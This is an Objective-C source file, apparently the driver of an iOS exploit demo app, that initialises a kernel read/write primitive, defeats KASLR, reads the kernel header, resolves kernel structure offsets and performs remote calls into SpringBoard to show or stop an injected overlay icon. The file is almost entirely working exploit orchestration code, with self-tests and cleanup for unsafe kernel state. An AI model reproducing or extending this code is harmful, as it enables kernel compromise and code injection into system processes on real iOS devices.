#import "bridging_header.h"
#import "bulk_session_lease.h"
#import "demo_remote.h"
#import "demo_target.h"
#import "remotecall/duo_milestone.h"
#import "remotecall/duo_worker_io.h"
#import "krw.h"
#import "krw_private.h"
#import "rc_compat.h"
#import "remotecall.h"

#import <mach-o/loader.h>

static void DemoLog(NSString *line)
{
    NSLog(@"[Demo] %@", line);
    static NSFileHandle *handle;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        NSString *path = [NSHomeDirectory()
            stringByAppendingPathComponent:@"Documents/Demo.log"];
        [NSFileManager.defaultManager createFileAtPath:path
                                              contents:nil
                                            attributes:nil];
        handle = [NSFileHandle fileHandleForWritingAtPath:path];
        [handle seekToEndOfFile];
    });

    NSData *data = [[line stringByAppendingString:@"\n"]
        dataUsingEncoding:NSUTF8StringEncoding];
    @try {
        [handle writeData:data];
    } @catch (__unused NSException *exception) {
    }
}

static NSData *DefaultIconData(void)
{
    NSString *path = [NSBundle.mainBundle
        pathForResource:@"revealer_squircle" ofType:@"png"];
    return path ? [NSData dataWithContentsOfFile:path] : nil;
}

static void ReportRemoteCallStage(void (^report)(DemoPhase), NSInteger stage)
{
    switch (stage) {
        case 0: report(DemoPhaseFind); break;
        case 1: report(DemoPhaseRemoteCall); break;
        case 2: report(DemoPhaseRemoteCall2); break;
        case 3: report(DemoPhaseRemoteCall3); break;
        default: break;
    }
}

static BOOL RunDuoOperation(BOOL runOverlay, BOOL stopOverlay,
                            NSData *iconData,
                            void (^report)(DemoPhase),
                            pid_t *remotePID, NSString **errorOut)
{
    if (!iconData && runOverlay && !stopOverlay) iconData = DefaultIconData();
    if (iconData.length > 1024 * 1024) {
        if (errorOut) *errorOut = @"overlay icon exceeds 1 MiB";
        return NO;
    }
    RCDuoWorkerIOPrepareLocalToken();
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        RCDuoWorkerIOServer();
    });

    RCDuoWorkerIO io = {.fd = -1};
    NSError *error = nil;
    BOOL connected = RCDuoWorkerIOConnect(&io, NULL, &error);
    BOOL attached = connected && krw_duo_attach_worker_io(&io, &error);
    BOOL passed = NO;
    if (attached && stopOverlay) {
        passed = krw_duo_remote_stop(^(NSInteger stage) {
            if (report) ReportRemoteCallStage(report, stage);
        }, ^(NSString *line) {
            DemoLog(line);
        }, &error);
    } else if (attached && runOverlay) {
        passed = krw_duo_remote_call_with_icon(iconData, ^(NSInteger stage) {
            if (report) ReportRemoteCallStage(report, stage);
        }, ^(NSString *line) {
            DemoLog(line);
        }, &error);
    } else if (attached) {
        passed = krw_duo_getpid(remotePID, ^(NSString *line) {
            DemoLog(line);
        }, &error);
    }

    if (attached) krw_duo_detach_worker_io();
    if (io.fd >= 0 && !krw_duo_worker_io_quarantined()) {
        RCDuoWorkerIOQuiesce(&io, NULL);
        RCDuoWorkerIOClose(&io);
    }
    if (!passed) {
        NSString *message = [NSString stringWithFormat:@"Duo %@ failed: %@",
            stopOverlay ? @"stop" : (runOverlay ? @"RemoteCall" : @"getpid"),
            error.localizedDescription ?: @"unknown error"];
        DemoLog(message);
        if (errorOut) *errorOut = message;
    }
    return passed;
}

static BOOL RunDuo(void (^report)(DemoPhase))
{
    return RunDuoOperation(YES, NO, nil, report, NULL, NULL);
}

static BOOL RunLegacyOperation(BOOL stopOverlay, NSData *iconData,
                               void (^report)(DemoPhase),
                               NSString **errorOut)
{
    if (!iconData && !stopOverlay) iconData = DefaultIconData();
    if (!rc_compat_init()) {
        NSString *message = @"legacy compatibility layout is unavailable";
        DemoLog(message);
        if (errorOut) *errorOut = message;
        return NO;
    }

    NSString *error = nil;
    if (!RCBulkSessionAdmit(&error)) {
        DemoLog(error);
        if (errorOut) *errorOut = error;
        return NO;
    }
    if (!RCBulkSessionBegin(&error)) {
        NSString *message = [NSString stringWithFormat:
            @"bulk session begin failed; reboot before retrying: %@", error];
        DemoLog(message);
        if (errorOut) *errorOut = message;
        return NO;
    }

    int status = stopOverlay ?
        rc_stop(^(NSInteger stage) {
            ReportRemoteCallStage(report, stage);
        }) :
        rc_run_with_icon(iconData, ^(NSInteger stage) {
            ReportRemoteCallStage(report, stage);
        });

    NSString *endError = nil;
    if (!RCBulkSessionEnd(&endError)) {
        NSString *message = [NSString stringWithFormat:
            @"bulk session end failed; reboot before retrying: %@", endError];
        DemoLog(message);
        if (errorOut) *errorOut = message;
        return NO;
    }
    if (status != 0) {
        NSString *message = [NSString stringWithFormat:
            @"RemoteCall %@ failed: %d", stopOverlay ? @"stop" : @"run",
            status];
        DemoLog(message);
        if (errorOut) *errorOut = message;
        return NO;
    }
    return YES;
}

static BOOL RunLegacy(void (^report)(DemoPhase))
{
    return RunLegacyOperation(NO, nil, report, NULL);
}

static BOOL DemoRunOverlay(BOOL stopOverlay, NSData *iconData,
                             void (^progress)(NSInteger stage),
                             NSString **errorMessage)
{
    if (!krw_is_ready()) {
        if (errorMessage) *errorMessage = @"KRW session is not active";
        return NO;
    }
    NSString *layoutError = nil;
    if (!RCDemoResolveTarget(&layoutError)) {
        if (errorMessage) *errorMessage = layoutError ?:
            @"RemoteCall layout resolution failed";
        return NO;
    }
    RCDemoTarget target = RCDemoCurrentTarget();
    if (target == RCDemoTargetUnsupported) {
        if (errorMessage) *errorMessage = @"SpringBoard RemoteCall is not supported on this boot";
        return NO;
    }
    if (target == RCDemoTargetDuo) {
        return RunDuoOperation(!stopOverlay, stopOverlay,
            stopOverlay ? nil : iconData, nil, NULL, errorMessage);
    }
    return RunLegacyOperation(stopOverlay,
        stopOverlay ? nil : iconData, nil, errorMessage);
}

BOOL DemoRemoteCallUsingExistingSession(NSData *iconData,
                                        void (^progress)(NSInteger stage),
                                        NSString **errorMessage)
{
    return DemoRunOverlay(NO, iconData, progress, errorMessage);
}

BOOL DemoRemoteStopUsingExistingSession(void (^progress)(NSInteger stage),
                                        NSString **errorMessage)
{
    return DemoRunOverlay(YES, nil, progress, errorMessage);
}

void KRWSelfTestRun(void (^completion)(BOOL))
{
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        BOOL passed = NO;
        KRWInfo info = {0};
        NSString *layoutError = nil;
        uint32_t magic = 0;
        const RCDemoLayout *layout = NULL;
        int status = krw_init(^(NSString *line) {
            DemoLog(line);
        });
        if (status != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:
                @"KRW SELFTEST init failed: %@", krw_last_error()]);
            goto cleanup;
        }

        info = krw_info();
        if (!krw_uses_socket_carrier()) {
            DemoLog(@"KRW SELFTEST socket carrier is not active");
            goto cleanup;
        }
        if (krw_kreadbuf(info.kernelBase, &magic, sizeof(magic)) !=
                KRWStatusOK || magic != MH_MAGIC_64) {
            DemoLog([NSString stringWithFormat:
                @"KRW SELFTEST kernel header read failed: magic=%#x error=%@",
                magic, krw_last_error()]);
            goto cleanup;
        }
        if (!RCDemoResolveTarget(&layoutError) ||
            !(layout = RCDemoCurrentLayout())) {
            DemoLog([NSString stringWithFormat:
                @"KRW SELFTEST layout failed: %@",
                layoutError ?: @"unknown error"]);
            goto cleanup;
        }
        DemoLog([NSString stringWithFormat:
            @"KRW SELFTEST PASS va=%u tro=%#x ast=%#x ctid=%#x guard=%#x action=%#x carrier=socket",
            layout->kernel_va_bits, layout->thread_t_tro,
            layout->thread_ast, layout->thread_ctid,
            layout->task_exc_guard, layout->exception_action_size]);
        passed = YES;

cleanup:;
        int cleanupStatus = krw_deinit();
        if (cleanupStatus != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:
                @"KRW SELFTEST cleanup failed: %@", krw_last_error()]);
            passed = NO;
        }
        finish(passed);
    });
}

void RCGetPIDSelfTestRun(void (^completion)(BOOL))
{
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        BOOL passed = NO;
        NSString *layoutError = nil;
        pid_t remotePID = -1;
        int status = krw_init(^(NSString *line) {
            DemoLog(line);
        });
        if (status != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:
                @"RC GETPID init failed: %@", krw_last_error()]);
            goto cleanup;
        }

        if (!RCDemoResolveTarget(&layoutError) ||
            RCDemoCurrentTarget() != RCDemoTargetDuo) {
            DemoLog([NSString stringWithFormat:
                @"RC GETPID layout failed: %@",
                layoutError ?: @"42-bit Duo layout is unavailable"]);
            goto cleanup;
        }

        passed = RunDuoOperation(NO, NO, nil, nil, &remotePID, NULL);
        if (passed) {
            DemoLog([NSString stringWithFormat:
                @"RC GETPID SELFTEST PASS pid=%d carrier=socket", remotePID]);
        }

cleanup:;
        if (krw_duo_worker_io_quarantined()) {
            DemoLog(@"RC GETPID cleanup quarantined the worker; app retained and reboot required");
            return;
        }
        int cleanupStatus = krw_deinit();
        if (cleanupStatus != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:
                @"RC GETPID cleanup failed: %@", krw_last_error()]);
            passed = NO;
        }
        finish(passed);
    });
}

void RemoteCallRun(void (^phase)(DemoPhase))
{
    void (^report)(DemoPhase) = [phase copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        report(DemoPhaseKASLR);
        int status = krw_init(^(NSString *line) {
            DemoLog(line);
            if ([line containsString:@"KASLR RESOLVED"] ||
                [line containsString:@"KASLR CACHE HIT"]) {
                report(DemoPhaseExploit);
            }
        });
        if (status != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:@"krw_init failed: %@",
                krw_last_error()]);
            int cleanup = krw_deinit();
            if (cleanup != KRWStatusOK) {
                DemoLog([NSString stringWithFormat:
                    @"KRW cleanup after initialization failure failed: %@",
                    krw_last_error()]);
            }
            report(DemoPhaseFailed);
            return;
        }

        KRWInfo info = krw_info();
        DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx",
            info.kernelSlide, info.kernelBase]);

        NSString *layoutError = nil;
        if (!RCDemoResolveTarget(&layoutError)) {
            DemoLog([NSString stringWithFormat:
                @"RemoteCall layout resolution failed: %@",
                layoutError ?: @"unknown error"]);
            krw_deinit();
            report(DemoPhaseFailed);
            return;
        }

        RCDemoTarget target = RCDemoCurrentTarget();
        BOOL duoRemoteCall = target == RCDemoTargetDuo;
        const RCDemoLayout *layout = RCDemoCurrentLayout();
        DemoLog([NSString stringWithFormat:
            @"RemoteCall layout=%@ va=%u proc_ro=%#x task=%#x threads=%#x "
             "tro=%#x ast=%#x ctid=%#x guard=%#x ipc=%#x/%#x/%#x name=%#x(%u)",
            duoRemoteCall ? @"duo" : @"legacy", layout->kernel_va_bits,
            layout->proc_ro, layout->proc_ro_task, layout->task_threads,
            layout->thread_t_tro, layout->thread_ast, layout->thread_ctid,
            layout->task_exc_guard, layout->task_itk_space,
            layout->ipc_space_table,
            layout->ipc_port_kobject, layout->proc_name[0],
            layout->proc_name_count]);

        pid_t springBoardPID = RCDemoPIDForName("SpringBoard");
        if (springBoardPID <= 1) {
            DemoLog(@"SpringBoard process lookup failed");
            krw_deinit();
            report(DemoPhaseFailed);
            return;
        }
        DemoLog([NSString stringWithFormat:@"SpringBoard pid=%d",
            springBoardPID]);

        if (!duoRemoteCall && !RCBulkSessionAdmit(&layoutError)) {
            DemoLog(layoutError ?: @"bulk session admission failed");
            krw_deinit();
            report(DemoPhaseFailed);
            return;
        }

        BOOL passed = duoRemoteCall ? RunDuo(report) : RunLegacy(report);
        // Demo suspends and exits after Done. Restore the socket's six kernel
        // queue words before that exit; closing the live socket cannot do it.
        if (duoRemoteCall && krw_duo_worker_io_quarantined()) {
            DemoLog(
                @"KRW cleanup skipped because RemoteCall retained an unsafe worker");
            passed = NO;
        } else if (!duoRemoteCall && rc_session_unsafe()) {
            DemoLog(
                @"KRW cleanup skipped because RemoteCall retained an unsafe mutex; reboot required");
            passed = NO;
        } else {
            int cleanup = krw_deinit();
            if (cleanup != KRWStatusOK) {
                DemoLog([NSString stringWithFormat:@"KRW cleanup failed: %@",
                    krw_last_error()]);
                passed = NO;
            }
        }
        report(passed ? DemoPhaseDone : DemoPhaseFailed);
    });
}
